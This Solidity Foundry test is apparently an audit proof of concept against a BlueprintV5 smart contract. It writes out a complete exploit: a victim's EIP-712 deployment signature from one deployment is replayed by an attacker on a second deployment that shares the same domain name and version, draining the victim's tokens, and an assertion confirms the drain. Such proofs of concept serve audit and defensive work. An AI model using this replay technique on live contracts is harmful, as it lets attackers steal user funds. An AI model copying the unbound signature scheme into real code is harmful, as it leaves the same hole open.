// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_391_L05_r1 is ExhibitHarness {
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address constant ATTACKER = address(0xBAD);

    function _setupPayment(BlueprintV5 bp) private {
        bp.addPaymentAddress(address(mockToken));
        bp.setCreateAgentTokenCost(address(mockToken), 100e18);
        bp.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createAndPickup(BlueprintV5 bp, bytes32 pid, address user) private returns (bytes32 reqId) {
        vm.prank(user);
        reqId = bp.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));
        vm.prank(WORKER);
        bp.submitDeploymentRequest(pid, reqId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address user = vm.addr(0xA11CE);
        _attacker(ATTACKER);
        _victim(user);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Chain A: blueprint
        _setupPayment(blueprint);
        mockToken.mint(user, 10000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = bytes32(uint256(1));
        bytes32 reqIdA = _createAndPickup(blueprint, pid, user);

        string memory cfg = "config";
        bytes32 digestA = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digestA);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Chain B: second deployment with same EIP-712 name/version
        BlueprintV5 bp2 = new BlueprintV5();
        bp2.initialize();
        bp2.setFeeCollectionWalletAddress(address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578));
        _setupPayment(bp2);
        vm.prank(user);
        mockToken.approve(address(bp2), type(uint256).max);

        bytes32 reqIdB = _createAndPickup(bp2, pid, user);

        // Attacker replays chain A signature on chain B
        uint256 balBefore = mockToken.balanceOf(user);
        vm.prank(ATTACKER);
        bp2.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqIdB, cfg, sig);
        uint256 balAfter = mockToken.balanceOf(user);

        assertLt(balAfter, balBefore, "cross-chain replay did not drain funds");
    }
}
